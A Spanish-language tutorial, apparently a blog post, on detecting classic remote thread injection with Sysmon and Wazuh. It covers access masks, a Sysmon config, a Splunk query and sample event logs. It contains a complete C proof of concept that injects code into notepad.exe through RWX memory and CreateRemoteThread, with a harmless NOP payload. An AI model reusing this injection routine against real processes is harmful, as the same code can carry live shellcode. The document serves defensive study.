# Hunt Process Injection – (RTI) Part 1: RWX-Based (Win32 API) with Sysmon & Wazuh

Se ha observado que determinados **especímenes utilizados en campañas avanzadas** emplean técnicas de **inyección de código en procesos legítimos** durante las fases finales de su ejecución. Dentro de este subconjuto amplio de tácticas de la **T1055**, una de las variantes más conocidas y documentadas es la **Remote Thread Injection (RTI)**, en la que el atacante injecta código en otro proceso (normalmente legítimo) y fuerza su ejecución, por ejemplo, mediante la creación de un hilo remoto. 

En el informe “Global Threat Intelligence Report – 2024” de BlackBerry, se identifica Process Injection como una de las TTPs más utilizadas, donde también se describen explícitamente los métodos más clásicos (RWX-Based) aun vigentes en varias familias de malware:

`VirtualAllocEx` 

`WriteProcessMemory`

`CreateRemoteThread`

Otra evidencia, el análisis público de 2024 de **REMCOS** realizado por **Elastic Security Labs** se documenta la capacidad de inyección implementada por esa familia.

![Análisis REMCOS — Elastic Security Labs](T1055/RTI-RWX-Win32/images/remcos1.png)

**Picus Labs – Red Report 2025:** De un conjunto de muestras analizadas (más de un millón de archivos), **T1055** aparece como la **más frecuente** entre las acciones maliciosas registradas.

![Picus Red Report 2025 — T1055 entre las TTPs más frecuentes](T1055/RTI-RWX-Win32/images/picus2.png)

De manera práctica, proveedores de soluciones de seguridad como **Splunk** ya publican reglas de detección activas, mencionando a **Qakbot** como ejemplo.

```go
`sysmon` EventCode=8 TargetImage IN ("*\\Taskmgr.exe", "*\\calc.exe", "*\\notepad.exe", "*\\rdpclip.exe", "*\\explorer.exe", "*\\wermgr.exe", "*\\ping.exe", "*\\OneDriveSetup.exe", "*\\dxdiag.exe", "*\\mobsync.exe", "*\\msra.exe", "*\\xwizard.exe","*\\cmd.exe", "*\\powershell.exe") 
| stats count min(_time) as firstTime max(_time) as lastTime by EventID Guid NewThreadId ProcessID SecurityID SourceImage SourceProcessGuid SourceProcessId StartAddress StartFunction StartModule TargetImage TargetProcessGuid TargetProcessId UserID dest parent_process_exec parent_process_guid parent_process_id parent_process_name parent_process_path process_exec process_guid process_id process_name process_path signature signature_id user_id vendor_product 
| `security_content_ctime(firstTime)` 
| `security_content_ctime(lastTime)` 
| `windows_process_injection_remote_thread_filter`
```

Como se puede observar, este patrón está lejos de estar obsoleto, de hecho, sigue muy vigente, y el motivo es simple, los principios fundamentales de esta **TTP** siguen siendo la base técnica sobre la que se construyen variantes mucho más avanzadas, como ***Process Hollowing*,** ***Thread Hijacking***, ***APC Injection*** y demás.

### Por qué esta serie está organizada por partes

Esta primera parte se centra en la variante más clásica:

**RTI mediante RWX (PAGE_EXECUTE_READWRITE)** usando **APIs estándar** (Win32 API)

(`OpenProcess → VirtualAllocEx → WriteProcessMemory → CreateRemoteThread`).

Es la forma más básica y directa de RTI, la más documentada y la más fácil de detectar. Pero, es también la menos utilizada por TAs avanzados hoy día, precisamente por su baja o nula evasión. Esta estructura nos permitirá avanzar desde las bases más básicas (RTI clásica) hasta las variantes que **ya no pueden detectarse con cualquier tipo de telemetría “tradicional".**

```go
	 [Vector inicial] (Clickfix via powershell invoke/assembly) // EJ
           │
           ▼
   (Proceso A legítimo) EventID 1
           │
           │ 1. OpenProcess(PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_CREATE_THREAD) EventID 10
           ▼
     (Proceso B víctima)
       notepad.exe
           ▲
           │ 2. VirtualAllocEx() → RWX
           │ 3. WriteProcessMemory()
           │ 4. CreateRemoteThread() EventID 8
           └─── El proceso B ejecuta código que no es suyo
```

### **OpenProcess** & **GrantedAccess**

Antes de analizar y correlacionar la telemetría generada por Sysmon, es importante aclarar un punto clave del primer paso del flujo: **la apertura del proceso target**.

En la **variante más basica de RTI (RWX / Win32 API)**, el atacante requiere llamar a `OpenProcess` para obtener un *handle* al proceso destino con los permisos adecuados.

Lo que sí cambia entre atacantes es **qué permisos solicitan**:

- Algunos piden lo más simple y directo:
    
    `PROCESS_ALL_ACCESS` 
    
- Otros solicitan únicamente los permisos mínimos requeridos para la inyección:

```csharp
PROCESS_VM_WRITE
PROCESS_VM_OPERATION
PROCESS_CREATE_THREAD
```

Esto **no cambia o suprime el tipo de evento** en Sysmon:

Siempre será un **EventID 10 (ProcessAccess).**

![Sysmon EventID 10 — ProcessAccess (OpenProcess)](T1055/RTI-RWX-Win32/images/sysmonevidence3.png)

![Sysmon — detalle GrantedAccess en ProcessAccess](T1055/RTI-RWX-Win32/images/processaccess4.png)

Lo que sí cambia es el valor de **GrantedAccess**, que describe el nivel de permisos concedidos al proceso atacante.

Ejemplos:

- Si se usa `PROCESS_ALL_ACCESS`:

![OpenProcess con PROCESS_ALL_ACCESS — código POC](T1055/RTI-RWX-Win32/images/code5.png)

En Sysmon se reflejará:

```
GrantedAccess: 0x1FFFFF
```

![Sysmon EventID 10 — GrantedAccess 0x1FFFFF](T1055/RTI-RWX-Win32/images/processa6.png)

- Y si se usan permisos mínimos:

![OpenProcess con permisos mínimos para RTI — código POC](T1055/RTI-RWX-Win32/images/image%206.png)

Sysmon:

```c
GrantedAccess: 
0x102A
0x120A
0x142A
```

![Sysmon EventID 10 — GrantedAccess 0x102A](T1055/RTI-RWX-Win32/images/image%207.png)

Menos llamativo, pero sigue implicando escritura remota y creación de hilos (además de los eventos en sysmon), algo “poco común” en actividad legítima.

En algunas configuraciones de sysmon, algunos ejemplos incluyen valores de **AccessMask** como:

```
0x1A0
```

Pero, basándonos en la documentación de acceso a procesos de [Windows](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights) (Process Security and Access Rights):

Los permisos necesarios para realizar inyección vía Win32 API son los siguientes:

```c
PROCESS_VM_OPERATION  (0x0008)
PROCESS_VM_WRITE      (0x0020)
PROCESS_CREATE_THREAD (0x0002)
```

Y este **AccessMask (**0x1A0**) no contiene** dos de los derechos necesarios para RTI:

```c
PROCESS_VM_OPERATION   (0x0008)
PROCESS_CREATE_THREAD  (0x0002)
```

Sin **VM_OPERATION**, no es posible reservar memoria remota (**VirtualAllocEx**).

![PROCESS_VM_OPERATION (0x0008) — documentación Microsoft](T1055/RTI-RWX-Win32/images/image%208.png)

Sin **CREATE_THREAD**, no es posible ejecutar un hilo remoto (**CreateRemoteThread**).

![CreateRemoteThread — documentación Microsoft](T1055/RTI-RWX-Win32/images/image%209.png)

Sin estos dos permisos, ninguna forma de RTI basada en Win32 API es posible.

Entonces… ¿qué representa realmente un **AccessMask** como **0x1A0**?

Si se descompone según la tabla oficial de Microsoft:

```c
0x1A0 = 0x100 + 0x80 + 0x20
```

Un AccessMask de esta familia incluye derechos como:

- `PROCESS_SET_QUOTA` (**0x0100**)
- `PROCESS_CREATE_PROCESS` (**0x0080**)
- `PROCESS_VM_WRITE` (**0x0020**)

Esto lo asocia a diferentes escenarios:

- Ajuste de límites de recursos del proceso (working set, quotas)
- Operaciones relacionadas con la herencia de procesos (atributo ParentProcess)
- Escritura en memoria **ya existente**, previamente asignada por el propio proceso destino

Pero **NO** a inyecciones basadas en ejecución remota.

Por qué no debe usarse como indicador primario de RTI (CLÁSICO)

- Puede representar operaciones completamente benignas.
- No contiene los permisos necesarios para RTI (`PROCESS_VM_OPERATION` y `PROCESS_CREATE_THREAD`).

## **Sysmon config**

La mayoría de configuraciones públicas son algo **restrictivas** en ciertos eventos, especialmente en uno de los que más nos interesa, **Event ID 10 (ProcessAccess).** 

Estas configs terminan filtrando actividades legítimas, y bastante ruido, pero, en algunos casos, también suprimen eventos relacionados con por ej técnicas de inyección básicas de RTI que es justo lo que estamos abarcando.

En este caso partí de la siguiente configuración:

- https://github.com/olafhartong/sysmon-modular/blob/master/sysmonconfig.xml

```
Sysmon-Modular
```

Pero, con las reglas que tiene predefinidas no había manera de detectar este RTI

¿Por qué ocurre esto?

La explicación está en cómo funcionan sus reglas y no en que sysmon tenga un problema.

Los eventos críticos para **T1055** están configurados con:

```c
<ProcessAccess onmatch="include">
 … reglas muy específicas …
</ProcessAccess>
```

![Sysmon — ProcessAccess onmatch include](T1055/RTI-RWX-Win32/images/image%2010.png)

Según la documentación de Sysmon, cuando se utiliza onmatch="include", solo se registran los eventos que coinciden con alguna de las reglas definidas, todo lo demás se descarta.

Esto implica que:

Si el acceso entre procesos no coincide con esas rutas, DLLs o permisos concretos, o si la técnica de inyección no usa los patrones previstos, Sysmon no genera ese evento, y por tanto, no puede ser detectado de manera eficiente.

Pero esto se puede solucionar de manera “sencilla”, eliminando completamente el onmatch=”include” y usando solo la lista de exclude:

```c
<!-- Event ID 10 == ProcessAccess - exclude -->
<RuleGroup groupRelation="or">
  <ProcessAccess onmatch="exclude">
    <Rule groupRelation="and">
      <SourceImage condition="is">C:\Windows\system32\svchost.exe</SourceImage>
      <TargetImage condition="is">C:\Windows\System32\VBoxService.exe</TargetImage>
    </Rule>
<Rule groupRelation="and">
  <SourceImage condition="is">C:\Windows\system32\svchost.exe</SourceImage>
  <TargetImage condition="is">C:\Windows\system32\svchost.exe</TargetImage>
</Rule>
<Rule groupRelation="and">
  <SourceImage condition="end with">Explorer.exe</SourceImage>
  <TargetImage condition="is">C:\Windows\system32\mmc.exe</TargetImage>
</Rule>
<Rule groupRelation="and">
  <SourceImage condition="end with">ctfmon.exe</SourceImage>
  <TargetImage condition="is">C:\Windows\system32\mmc.exe</TargetImage>
</Rule>
<Rule groupRelation="and">
  <SourceImage condition="is">C:\Windows\system32\svchost.exe</SourceImage>
  <TargetImage condition="is">C:\Windows\system32\mmc.exe</TargetImage>
</Rule>
<Rule groupRelation="and">
  <SourceImage condition="is">C:\Windows\Explorer.EXE</SourceImage>
  <TargetImage condition="is">C:\Program Files (x86)\Microsoft\EdgeWebView\Application\142.0.3595.94\msedgewebview2.exe</TargetImage>
</Rule>
<Rule groupRelation="and">
  <SourceImage condition="is">C:\Windows\Explorer.EXE</SourceImage>
  <TargetImage condition="is">C:\Windows\SystemApps\Microsoft.Windows.StartMenuExperienceHost_cw5n1h2txyewy\StartMenuExperienceHost.exe</TargetImage>
</Rule>
<Rule groupRelation="and">
  <SourceImage condition="is">C:\Windows\Explorer.EXE</SourceImage>
  <TargetImage condition="is">C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe</TargetImage>
</Rule>
<Rule groupRelation="and">
  <SourceImage condition="is">C:\Windows\Explorer.EXE</SourceImage>
  <TargetImage condition="is">C:\Windows\SystemApps\Microsoft.Windows.Search_cw5n1h2txyewy\SearchApp.exe</TargetImage>
</Rule>
  </ProcessAccess>
</RuleGroup>
```

Contras de esta estrategia: 

El principal problema de esta config es que se generará un volumen alto de eventos con Event ID 10 (ProcessAccess). Al eliminar el onmatch="include" dejamos de filtrar por patrones estrictos, y Sysmon comienza a registrar prácticamente todas las operaciones de acceso entre procesos, lo cual incrementa de manera notable el nivel de ruido.

Es importante destacar **que cada entorno es diferente,** aplicaciones instaladas, herramientas internas, servicios, etc. **Por ello, el responsable de ajustar y depurar la lista de exclusiones es quien además, deberá adaptarla a su infraestructura para mantener un equilibrio razonable entre visibilidad y volumen de eventos**.

La contraparte positiva es que, una vez afinado, estas configuraciones proporcionan una **cobertura mucho más amplia y fiable para detectar T1055**, y cualquier otro tipo de técnica al no depender de rutas, patrones o comportamientos estrictamente predefinidos. En lugar de filtrar demasiado pronto, se obtiene una visión más cercana del comportamiento real del sistema, lo que permite identificar **actividades anómalas o potencialmente maliciosas**, sin depender de patrones predefinidos ni de una técnica específica.

**RIESGO DE VOLUMETRÍA**

Esta configuración puede generar un **volumen extremadamente alto de eventos con Event ID 10 (ProcessAccess)**. Esto puede resultar en:

- **Saturación del servidor Wazuh** si no está dimensionado adecuadamente
- **Costos elevados de almacenamiento** y procesamiento
- **Dificultad para identificar alertas reales** entre tanto ruido

Antes de aplicar esta configuración de Sysmon en producción, es importante:

1. **Ajustar la lista de exclusiones** según el comportamiento específico de su entorno
3. **Probar** en un entorno de laboratorio antes de considerar producción

**NO apliques esta configuración de Sysmon en producción sin haberla probado y ajustado primero en un entorno de pruebas.**

La contraparte positiva es que, una vez afinado, estas configuraciones proporcionan una **cobertura mucho más amplia y fiable para detectar T1055**, y cualquier otro tipo de técnica al no depender de rutas, patrones o comportamientos estrictamente predefinidos. En lugar de filtrar demasiado pronto, se obtiene una visión más cercana del comportamiento real del sistema, lo que permite identificar **actividades anómalas o potencialmente maliciosas**, sin depender de patrones predefinidos ni de una técnica específica.

---

Con la configuración de Sysmon ya “ajustada” y eliminadas las restricciones que impedían observar los eventos esenciales de **RTI**, por fin disponemos de la **telemetría completa** que necesitamos, un flujo limpio, sin exclusiones agresivas que oculten patrones, pero con suficiente reducción de ruido para trabajar cómodamente.

A partir de aquí, ya estamos en condiciones de pasar a lo importante:

**Analizar cómo se ve una inyección real en los logs**, aprender a identificar cada fase y ser capaces de correlacionar el comportamiento ante un RTI básico para finalmente generar un incidente en Wazuh.

## Looks Like Your Thread Skipped Leg Day

No vamos a detenernos en el despliegue del laboratorio en general (se asume que el lector ya dispone del lab y que tiene un mínimo de conocimientos de ambas herramientas), nos centraremos en la parte de las reglas y el AR. 

El foco aquí es **comprender la telemetría y aprender a leerla**.

Trabajaremos dentro de una maquina windows 10 en la que ya está desplegado el agente de wazuh y Sysmon con la configuración ajustada anteriormente.

Recomiendo tener preparadas las siguientes herramientas:

- **Visor de eventos / Sysmon**
- **Process Hacker 2**
- **mingw-w64 (para compilar los pocs)**

A continuación, analizaremos cada fase de la inyección y los eventos de Sysmon generados, no sin antes craftear dos **POCs** en **C** (uno ejecutará literalmente NOPs y cerrará el hilo por un RET y el segundo ejecuta otro proceso):

1. **POC 1 —> Payload inofensivo (NOPs + RET)**
    
    Este payload no realiza ninguna acción “maliciosa”, simplemente ejecuta unas instrucciones NOP y termina el hilo mediante un `RET`.
    
    Ideal para estudiar los eventos *base* de la inyección (EventID 10 y EventID 8) sin ruido adicional.
    
2. **POC 2 —> Shellcode que lanza un proceso hijo**
    
    Resulta muy útil para entender cómo Sysmon atribuye las acciones posteriores, el nuevo proceso aparece como si hubiera sido creado por el proceso **inyectado**, no por el proceso atacante.
    

Ambos POCs comparten el flujo RWX clásico:

```
OpenProcess → VirtualAllocEx → WriteProcessMemory → CreateRemoteThread
```

y permiten estudiar con claridad los eventos importantes:

- **EventID 1** — Creación de proceso atacante (main.exe)
- **EventID 10** — ProcessAccess (apertura del proceso víctima).
- **EventID 8** — CreateRemoteThread (ejecución de POC en el proceso remoto).
- **EventID 5** — ProcessTerminate (terminación del proceso atacante).

Comencemos con el primer POC:

```c
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

#define TARGET_PROCESS_NAME "notepad.exe"

DWORD find_process(const char *name) {

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(PROCESSENTRY32);

    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE)
        return 0;

    if (Process32First(snap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, name) == 0) {
                DWORD pid = pe.th32ProcessID;
                CloseHandle(snap);
                return pid;
            }
        } while (Process32Next(snap, &pe));
    }

    CloseHandle(snap);
    return 0;
}

// MAIN

int main() {

    // payload 4 NOP + RET
    unsigned char payload[] = { 0x90,0x90,0x90,0x90,0xC3 };

    DWORD pid = find_process(TARGET_PROCESS_NAME);
    if (!pid) {
        printf("[-] Could not find %s\n", TARGET_PROCESS_NAME);
        return 1;
    }

    printf("[+] %s found with PID %lu\n", TARGET_PROCESS_NAME, pid);

    DWORD desiredAccess = PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_CREATE_THREAD;

    HANDLE hProc = OpenProcess(desiredAccess, FALSE, pid);

    if (!hProc) {
        printf("[-] OpenProcess failed: %d\n", GetLastError());
        return 1;
    }

    printf("[+] OpenProcess OK (AccessMask = 0x%08X)\n", desiredAccess);

    LPVOID remote = VirtualAllocEx(
        hProc,
        NULL,
        sizeof(payload),
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );

    if (!remote) {
        printf("[-] VirtualAllocEx failed: %d\n", GetLastError());
        return 1;
    }

    printf("[+] Allocated RWX memory at %p\n", remote);

    if (!WriteProcessMemory(hProc, remote, payload, sizeof(payload), NULL)) {
        printf("[-] WriteProcessMemory failed: %d\n", GetLastError());
        return 1;
    }

    printf("[+] Wrote payload\n");

    HANDLE hThread = CreateRemoteThread(
        hProc,
        NULL,
        0,
        (LPTHREAD_START_ROUTINE)remote,
        NULL,
        0,
        NULL
    );

    if (!hThread) {
        printf("[-] CreateRemoteThread failed: %d\n", GetLastError());
        return 1;
    }

    printf("[+] Remote thread created\n");

    CloseHandle(hProc);
    return 0;
}
```

El propósito de este poc no es ejecutar nada malicioso como comentamos anteriormente, sino estudiar cómo Sysmon registra cada paso del ataque cuando se ejecuta un payload totalmente inofensivo.

El shellcode:

```c
unsigned char payload[] = { 0x90,0x90,0x90,0x90,0xC3 };
```

Consiste únicamente en **4 NOPs** seguidos de **un RET**, lo que provoca que el hilo remoto simplemente termine sin ejecutar nada adicional.

Esto hace que la telemetría resultante sea extremadamente limpia para análisis.

1. Enumeración de procesos (find_process)

```c
DWORD find_process(const char *name) {

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(PROCESSENTRY32);

    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE)
        return 0;

    if (Process32First(snap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, name) == 0) {
                DWORD pid = pe.th32ProcessID;
                CloseHandle(snap);
                return pid;
            }
        } while (Process32Next(snap, &pe));
    }

    CloseHandle(snap);
    return 0;
}

```

El POC comienza buscando el PID del proceso objetivo usando:

- `CreateToolhelp32Snapshot`
- `Process32First`
- `Process32Next`

Filtra por nombre (`notepad.exe`) y devuelve el PID.

---

2. Apertura del proceso (OpenProcess)

```c
DWORD desiredAccess = PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_CREATE_THREAD;
HANDLE hProc = OpenProcess(desiredAccess, FALSE, pid);
```

El acceso solicitado es:

- PROCESS_VM_OPERATION → permite operar en el espacio de memoria del proceso remoto.
- PROCESS_VM_WRITE → permite escribir memoria en el proceso remoto.
- PROCESS_CREATE_THREAD → permite crear nuevos hilos dentro del proceso remoto.

Sysmon lo registrará como:

- EventID 10 <—> ProcessAccess

Este será nuestro primer indicador de un comportamiento sospechoso.

---

3. Reserva de memoria remota (VirtualAllocEx)

```c
LPVOID remote = VirtualAllocEx(
    hProc,
    NULL,
    sizeof(payload),
    MEM_COMMIT | MEM_RESERVE,
    PAGE_EXECUTE_READWRITE
);
```

El POC reserva una región de memoria con permisos RWX (PAGE_EXECUTE_READWRITE) en el proceso remoto.

4. Escritura del payload en el proceso víctima (WriteProcessMemory)

```c
WriteProcessMemory(hProc, remote, payload, sizeof(payload), NULL)
```

Aquí se copia el shellcode dentro del proceso objetivo.

---

5. Creación de hilo remoto (CreateRemoteThread)

```c
HANDLE hThread = CreateRemoteThread(
    hProc,
    NULL,
    0,
    (LPTHREAD_START_ROUTINE)remote,
    NULL,
    0,
    NULL
);
```

Este es el paso final de la inyección y uno de los más importantes:

Sysmon registrará:

- EventID 8 — CreateRemoteThread

```c
CreateRemoteThread detected:
RuleName: technique_id=T1055,technique_name=Process Injection
UtcTime: 2025-12-04 23:09:54.001
SourceProcessGuid: {88dd07be-14c1-6932-a908-000000000900}
SourceProcessId: 1048
SourceImage: C:\Users\mod\Desktop\RTI\main.exe
TargetProcessGuid: {88dd07be-86cd-692f-cc00-000000000900}
TargetProcessId: 8324
TargetImage: C:\Windows\System32\notepad.exe
NewThreadId: 9956
StartAddress: 0x0000016063270000
StartModule: -
StartFunction: -
SourceUser: DESKTOP-U3L0927\mod
TargetUser: DESKTOP-U3L0927\mod
```

Incluyendo:

- PID del proceso atacante
- PID del proceso víctima
- StartAddress RWX
- TID del hilo creado

Este evento es importante para correlacionar que el proceso atacante desencadenó ejecución arbitraria dentro del proceso víctima.

Compilemos el poc y veamos los eventos en sysmon:

```c
gcc main.c -o main.exe
```

Y desde la CMD (en la maquina “victima”):

```c
main.exe
```

![POC 1 — salida de consola main.exe](T1055/RTI-RWX-Win32/images/image%2011.png)

Sysmon:

![Sysmon Event Viewer — secuencia de eventos POC 1](T1055/RTI-RWX-Win32/images/image%2012.png)

Revisemos cada evento:

EventID 1

```c
Process Create:
RuleName: technique_id=T1036,technique_name=Masquerading
UtcTime: 2025-12-05 15:56:10.712
ProcessGuid: {88dd07be-009a-6933-ec0a-000000000900}
ProcessId: 4528
Image: C:\Users\mod\Desktop\RTI\main.exe
FileVersion: -
Description: -
Product: -
Company: -
OriginalFileName: -
CommandLine: main.exe
CurrentDirectory: C:\Users\mod\Desktop\RTI\
User: DESKTOP-U3L0927\mod
LogonGuid: {88dd07be-866a-692f-90e5-040000000000}
LogonId: 0x4E590
TerminalSessionId: 1
IntegrityLevel: High
Hashes: SHA1=A76702A7736A9E2988BFC174C54F164FA4CED035,MD5=3951F0F6B8FB30D65A0D44C8B3DC80ED,SHA256=C861990020307DC55F75867437FF6B21257800215EBC3C6564F03A70EC52050A,IMPHASH=FDD4B31E4159759BF70A486671621F8A
ParentProcessGuid: {88dd07be-8b9f-692f-5301-000000000900}
ParentProcessId: 5156
ParentImage: C:\Windows\System32\cmd.exe
ParentCommandLine: "C:\Windows\system32\cmd.exe" 
ParentUser: DESKTOP-U3L0927\mod
```

- Identifica el proceso padre (ParentImage: cmd.exe) y el proceso hijo (Image: C:\Users\mod\Desktop\RTI\main.exe)
- IntegrityLevel: High indica ejecución con privilegios altos.

EventID 10:

```c
Process accessed:
RuleName: -
UtcTime: 2025-12-05 15:56:10.750
SourceProcessGUID: {88dd07be-009a-6933-ec0a-000000000900}
SourceProcessId: 4528
SourceThreadId: 10116
SourceImage: C:\Users\mod\Desktop\RTI\main.exe
TargetProcessGUID: {88dd07be-153a-6932-b908-000000000900}
TargetProcessId: 1048
TargetImage: C:\Windows\system32\notepad.exe
GrantedAccess: 0x102A
CallTrace: C:\Windows\SYSTEM32\ntdll.dll+9da64|C:\Windows\System32\KERNELBASE.dll+28d3e|C:\Users\mod\Desktop\RTI\main.exe+15b6|C:\Users\mod\Desktop\RTI\main.exe+10c9|C:\Users\mod\Desktop\RTI\main.exe+1416|C:\Windows\System32\KERNEL32.DLL+17374|C:\Windows\SYSTEM32\ntdll.dll+4cc91
SourceUser: DESKTOP-U3L0927\mod
TargetUser: DESKTOP-U3L0927\mod
```

Como comentamos más arriba, este es uno de los eventos más importantes en la detección de inyección de procesos.

Indica que main.exe abrió notepad.exe con permisos especialmente llamativos.

```
GrantedAccess: 0x102A
```

Este valor coincide exactamente con los derechos mínimos necesarios para preparar una inyección remota basada en Win32 API: PROCESS_VM_OPERATION, PROCESS_VM_WRITE y PROCESS_CREATE_THREAD.

Estos permisos del handle habilitan reservar memoria dentro del proceso víctima (mediante VirtualAllocEx con PAGE_EXECUTE_READWRITE), escribir en ella (WriteProcessMemory) y forzar la ejecución mediante un hilo remoto (CreateRemoteThread)

En resumen, este evento no demuestra que la inyección se haya completado, pero sí confirma que el atacante obtuvo las capacidades necesarias para ejecutarla. 


EventID 8:

```c
CreateRemoteThread detected:
RuleName: technique_id=T1055,technique_name=Process Injection
UtcTime: 2025-12-05 15:56:10.758
SourceProcessGuid: {88dd07be-009a-6933-ec0a-000000000900}
SourceProcessId: 4528
SourceImage: C:\Users\mod\Desktop\RTI\main.exe
TargetProcessGuid: {88dd07be-153a-6932-b908-000000000900}
TargetProcessId: 1048
TargetImage: C:\Windows\System32\notepad.exe
NewThreadId: 4488
StartAddress: 0x000001E82FBA0000
StartModule: -
StartFunction: -
SourceUser: DESKTOP-U3L0927\mod
TargetUser: DESKTOP-U3L0927\mod
```

Este evento indica que `main.exe` ha creado un **hilo dentro de `notepad.exe`**, lo que significa que el payload se ejecutará en el contexto del proceso víctima.

- `NewThreadId` permite correlacionar la ejecución de código con el proceso objetivo.
- `StartAddress` apunta a la dirección en memoria donde comienza la ejecución del código inyectado, en inyecciones clásicas, `StartModule` y `StartFunction` suelen aparecer vacíos.

**Importancia de cara a la detección:**

- EventID 10 confirma que se obtuvieron los permisos necesarios para la inyección.
- EventID 8 confirma que el hilo se creó y el código realmente puede ejecutarse dentro del proceso víctima.
- La combinación **EventID 1 + EventID 10 + EventID 8** nos da la señal más clara de una inyección de proceso usando técnicas Win32 clásicas, permitiendo una detección eficiente y más confiable que con un solo evento.

EventID 5:

```c
Process terminated:
RuleName: -
UtcTime: 2025-12-05 15:56:10.758
ProcessGuid: {88dd07be-009a-6933-ec0a-000000000900}
ProcessId: 4528
Image: C:\Users\mod\Desktop\RTI\main.exe
User: DESKTOP-U3L0927\mod
```

Este evento simplemente indica que main.exe ha finalizado su ejecución tras completar su flujo. Permite delimitar la ventana temporal en la que ocurrieron los eventos EventID 1, EventID 10, EventID 8 y cerrar la secuencia lógica del ataque.

EventID 13:

```c
Registry value set:
RuleName: -
EventType: SetValue
UtcTime: 2025-12-05 15:56:10.758
ProcessGuid: {88dd07be-009a-6933-ec0a-000000000900}
ProcessId: 4528
Image: C:\Users\mod\Desktop\RTI\main.exe
TargetObject: HKLM\System\CurrentControlSet\Services\bam\State\UserSettings\S-1-5-21-3957284508-53453405-4283889722-1001\\Device\HarddiskVolume2\Users\mod\Desktop\RTI\main.exe
Details: Binary Data
User: DESKTOP-U3L0927\mod
```

Este EventID corresponde a la actualización que realiza el servicio **BAM (Background Activity Moderator)**, encargado de registrar la actividad reciente de los procesos para gestionar políticas de energía y suspensión.

Process Hacker:

`Notepad.exe (PID) → Propiedades → Memory.` 

Como puede observarse, la región de memoria en la dirección `0x1e82fba0000` del proceso objetivo tiene asignados permisos RWX (lectura, escritura y ejecución).

En este caso veis dos regiones con RWX pero no hay que alarmarse, es por tema de pruebas.

Puedes repetir el POC cuantas veces desees, y cada ejecución se verá reflejada en Process Hacker, confirmando de forma visual la asignación de memoria ejecutable en el proceso víctima

![Process Hacker — región RWX en notepad.exe](T1055/RTI-RWX-Win32/images/image%2013.png)

# WAZUH

## **NO apliques esta configuración directamente en entornos de producción sin testearlo de manera estricta antes.**
Esta implementación está en un estado "**experimental**". **No recomiendo implementarla en producción** a menos que:

1. **Hayas probado y retesteado muy estrictamente** en un entorno de laboratorio idéntico o muy similar al que tienes en producción.
2. **Entiendas completamente** cada componente de tu entorno.
3. **Hayas validado** que tu infraestructura puede manejar el volumen de eventos generado.
4. **Tengas un plan de rollback** si algo sale mal.

**Riesgo crítico de volumetría:**

La configuración de Sysmon explicada anteriormente que **ingiere absolutamente todos los EventID 10 (ProcessAccess)** puede ser **fatal en cuanto a volumetría** si no consigues controlarla adecuadamente.

**Cada entorno es diferente:**

Esta configuración fue desarrollada y probada en un entorno específico. Tu entorno puede tener:
- **Pipelines customizados diferentes**
- **Múltiples clientes o índices separados**
- **Versiones diferentes de Wazuh/Filebeat**
- **Restricciones de recursos o políticas de seguridad**
- **ETC**

**Aplicar estas configuraciones sin entenderlas completamente puede romper tu entorno de seguridad.**

Si decides implementar esto, hazlo bajo tu propia responsabilidad, en un entorno de pruebas primero, y asegúrate de entender cada cambio antes de aplicarlo.

---

Antes de continuar, es importante aclarar que lo que se expone en este artículo **no es un método de detección global ni definitivo** para esta TTP. La inyección de procesos abarca múltiples variantes, algunas de ellas diseñadas específicamente para evadir herramientas basadas en eventos. Pretender cubrirlas todas sería imposible con la telemetría que proporcionan este tipo de soluciones.

Lo que sí es posible es **detectar parte del comportamiento base**, especialmente cuando el adversario continúa apoyándose en las APIs clásicas como hemos podido observar anteriormente.

Bajo esas condiciones, y dentro del alcance razonable que ofrecen herramientas como **Sysmon & Wazuh**, pueden establecerse correlaciones bastante útiles para identificar patrones sospechosos, como accesos entre procesos, asignaciones de memoria con permisos inusuales, creación de hilos remotos y demás.

Hasta este punto ya hemos visto lo mas importante:

**Entender cómo se ve una inyección real en los logs**, identificar sus artefactos en Sysmon e interpretar los eventos más destacables del flujo clásico de RTI.

Hemos verificado de forma manual:

- **EventID 1**
- **EventID 10**
- **EventID 8**
- **EventID 5**
- (y eventos secundarios como **ID 13**, derivados del BAM)

También hemos validado visualmente la acción mediante **Process Hacker**, confirmando la reserva RWX en el proceso víctima.

Es decir:

Ya sabemos cómo se ve el ataque, qué eventos son importantes y el por qué.

### Rule Config

Inicialmente pensé que la detección de esta TTP en Wazuh sería algo relativamente "sencillo"... crear reglas que detecten en cadena varios EventID´s en una ventana de tiempo y listo. Pero la realidad es que esto genera múltiples problemas y la solución resultó ser algo más compleja de lo esperado.

![cat.png](T1055/RTI-RWX-Win32/images/cat.png)

El mayor problema aquí como es obvio, es que necesitamos correlacionar eventos en una ventana de tiempo y transformar múltiples eventos individuales de sysmon (EventID 1, 10, 8, 5) en una única alerta crítica que represente la cadena completa del ataque.

Esto requiere de la siguiente "arquitectura":

1. **Reglas base** que registren los eventos sin generar alertas críticas individuales
2. **Reglas de flujo** que identifiquen eventos específicos del RTI y disparen un script de correlación
3. **Script de Active Response** que analice eventos recientes y detecte cadenas completas
4. **Regla final** que genere la alerta crítica única cuando se detecte una cadena RTI completa

Las reglas se organizan en una jerarquía de dependencias usando el atributo `<if_sid>`:

- Una regla con `<if_sid>61600</if_sid>` solo se activará si la regla 61600 se ha activado primero
- Si eliminas la regla 61600, todas las reglas que dependen de ella (61603, 61607, 61610, etc.) no funcionarán porque no encontrarán su regla padre
- Las dependencias crean una cadena: 60004 → 61600 → 61603/61607/etc → 110001/110002/etc

**Sobre `level` y `overwrite`:**

- `level="0"`: La regla procesa el evento internamente pero no genera alerta visible. El evento sigue disponible para reglas dependientes.
- `level="1"` o superior: La regla genera una alerta con ese nivel de severidad.
